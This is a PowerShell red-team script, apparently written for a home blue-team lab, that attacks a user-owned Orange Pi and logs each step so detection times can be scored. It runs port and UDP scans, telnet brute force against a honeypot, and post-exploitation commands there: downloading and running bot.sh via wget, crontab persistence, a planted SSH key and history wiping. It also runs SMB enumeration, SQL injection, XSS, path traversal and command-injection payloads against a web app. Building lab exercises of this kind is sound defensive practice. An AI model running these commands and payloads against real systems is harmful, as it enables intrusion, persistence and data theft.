# Red-team playbook for the Orange Pi blue-team lab - Windows version (no Kali needed).
# Uses only what ships with Windows 10/11: PowerShell, .NET sockets, curl.exe, ping.
# Attack ONLY your own Pi.   Run in PowerShell:
#   powershell -ExecutionPolicy Bypass -File .\redteam.ps1 -Target 192.168.50.1
# The log (redteam-<time>.log) has the same format as the Kali version, so scorecard.py
# can measure time-to-detect. Xmas/NULL/FIN scans need raw packets (nmap), so they are skipped.
param(
  [Parameter(Mandatory=$true)][string]$Target,
  [string[]]$Phases = @("recon","cred","honeypot","smb","web"),
  [int]$WebPort = 3003, [int]$HoneypotPort = 2222, [int]$TelnetPort = 2323
)
$ErrorActionPreference = "SilentlyContinue"
$Log = "redteam-{0}.log" -f (Get-Date -Format "yyyyMMdd-HHmmss")
function Mark($id, $text) {
  $line = "{0} {1} {2}" -f (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ"), $id, $text
  $line | Tee-Object -FilePath $Log -Append
}
function TcpTry($port, $ms = 300) {
  $c = New-Object System.Net.Sockets.TcpClient
  try { $ok = $c.ConnectAsync($Target, $port).Wait($ms) } catch { $ok = $false }
  $c.Close(); return $ok
}
function Telnet-Session($user, $pass, [string[]]$cmds) {
  $c = New-Object System.Net.Sockets.TcpClient
  try {
    $c.Connect($Target, $TelnetPort); $s = $c.GetStream(); $s.ReadTimeout = 1500
    $w = New-Object System.IO.StreamWriter($s); $w.NewLine = "`r`n"; $w.AutoFlush = $true
    $buf = New-Object byte[] 4096
    Start-Sleep -Milliseconds 800; try { [void]$s.Read($buf, 0, 4096) } catch {}
    $w.WriteLine($user); Start-Sleep -Milliseconds 700
    $w.WriteLine($pass); Start-Sleep -Milliseconds 1200
    foreach ($cmd in $cmds) { $w.WriteLine($cmd); Start-Sleep -Milliseconds 600 }
    $w.WriteLine("exit")
  } catch {} finally { $c.Close() }
}
function Http($path, $ua = "Mozilla/5.0", $method = "GET", $body = $null) {
  $url = "http://${Target}:${WebPort}$path"
  if ($body) {   # body via a temp file: PowerShell 5.1 strips quotes from native-command arguments
    $f = New-TemporaryFile; [IO.File]::WriteAllText($f.FullName, $body)
    curl.exe -s -o NUL -A $ua -X $method -H "Content-Type: application/json" --data-binary "@$($f.FullName)" --path-as-is $url
    Remove-Item $f.FullName }
  else { curl.exe -s -o NUL -A $ua -X $method --path-as-is $url }
}

function recon {
  Mark "T01" "TCP connect port scan 1-1024 (SYN burst)"
  1..1024 | ForEach-Object { [void](TcpTry $_ 60) }
  Mark "T02" "service probes with an Nmap user-agent"
  foreach ($p in 22,80,445,$HoneypotPort,$WebPort) { [void](TcpTry $p 500) }
  curl.exe -s -o NUL -A "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)" "http://${Target}:${WebPort}/"
  Mark "T06" "UDP port scan (60 ports)"
  $u = New-Object System.Net.Sockets.UdpClient
  foreach ($p in 1..60) { [void]$u.Send([byte[]](0,1,2,3), 4, $Target, $p) }
  $u.Close()
  Mark "T07" "ICMP ping flood (30 pings)"
  ping.exe -n 30 -w 200 $Target | Out-Null
}
function cred {
  Mark "T10" "SSH brute force on honeypot (connection burst)"
  1..20 | ForEach-Object { [void](TcpTry $HoneypotPort 400) }
  Mark "T11" "Telnet brute force on honeypot"
  foreach ($pw in "123456","root","admin","password","toor") { Telnet-Session "root" $pw @() }
}
function honeypot {
  Mark "T12" "interactive login + post-exploitation on honeypot (telnet)"
  Telnet-Session "root" "admin123" @("uname -a","id","cat /etc/passwd","ifconfig","ps aux",
    "wget http://example.com/bot.sh -O /tmp/bot.sh","chmod +x /tmp/bot.sh",
    "echo '* * * * * /tmp/bot.sh' | crontab -","echo ssh-rsa AAAAB3NzaLAB >> ~/.ssh/authorized_keys","history -c")
}
function smb {
  Mark "T13" "SMB enumeration (25 connections + net view)"
  1..25 | ForEach-Object { [void](TcpTry 445 400) }
  net.exe view "\\$Target" 2>&1 | Out-Null
}
function web {
  Mark "T20" "web vulnerability scan (Nikto user-agent)"
  foreach ($p in "/","/admin","/.env","/config.php","/server-status","/phpinfo.php") { Http $p "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)" }
  Mark "T21" "directory brute force (80 random paths)"
  1..80 | ForEach-Object { Http ("/" + [guid]::NewGuid().ToString("N").Substring(0,8)) "gobuster/3.6" }
  Mark "T22" "SQL injection UNION SELECT in URL"
  Http "/rest/products/search?q=qwert'))%20UNION%20SELECT%20id,email,password,4,5,6,7,8,9%20FROM%20Users--"
  Mark "T23" "SQL injection login bypass (POST)"
  Http "/rest/user/login" "Mozilla/5.0" "POST" '{"email":"'' or 1=1--","password":"x"}'
  Mark "T24" "reflected XSS probe"
  Http "/rest/products/search?q=<script>alert(1)</script>"
  Mark "T25" "path traversal"
  Http "/ftp/../../../../etc/passwd"
  Mark "T26" "command injection probe"
  Http "/api/ping?host=127.0.0.1;id"
  Mark "T27" "automated SQLi (sqlmap user-agent)"
  foreach ($q in "apple'","apple AND 1=1","apple' AND SLEEP(1)--") { Http ("/rest/products/search?q=" + [uri]::EscapeDataString($q)) "sqlmap/1.8#stable (https://sqlmap.org)" }
}

Mark "START" "target=$Target phases=[$($Phases -join ' ')] (windows)"
foreach ($p in $Phases) { & $p }
Mark "END" "done"
Write-Host "Log: $Log  -> copy to the Pi:  scp $Log orangepi@${Target}:~/labs/seclab/"
